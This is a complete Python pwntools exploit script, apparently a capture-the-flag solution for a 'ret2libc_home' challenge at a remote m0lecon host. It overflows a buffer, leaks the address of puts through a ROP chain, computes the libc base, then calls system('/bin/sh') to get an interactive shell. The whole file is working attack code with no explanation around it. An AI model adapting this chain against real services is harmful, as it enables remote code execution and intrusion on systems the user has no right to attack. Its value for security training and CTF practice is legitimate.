#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./ret2libc_home', checksec=False)
libc = ELF('./libc.so.6', checksec=False)


p = remote('offsec.m0lecon.it', 13580)

offset_ret = 136
ret_align = 0x000000000040101a
pop_rdi = elf.sym.pop_rdi_ret
puts_got = elf.got['puts']
puts_plt = elf.plt['puts']
vuln = elf.sym['vuln']

p.recvuntil(b"Write your message:\n")

stage1 = flat(
    b"A" * offset_ret,
    p64(ret_align),
    p64(pop_rdi),
    p64(puts_got),
    p64(puts_plt),
    p64(vuln)
)

p.sendline(stage1)
p.recvuntil(b"Postcard sent!\n")

leak = p.recvuntil(b"Design your dream postcard!")
leak_puts = u64(leak[:6].ljust(8 , b"\x00"))
log.info(f"puts leak = {leak_puts:#x}")

libc.address = leak_puts - libc.sym['puts']
log.info(f"libc base = {libc.address:#x}")

system = libc.sym['system']
binish = next(libc.search(b"/bin/sh\x00"))

p.recvuntil(b"Write your message:\n")

stage2 = flat(
    b"A" * offset_ret,
    p64(pop_rdi),
    p64(binish),
    p64(system)
)

p.sendline(stage2)
p.interactive()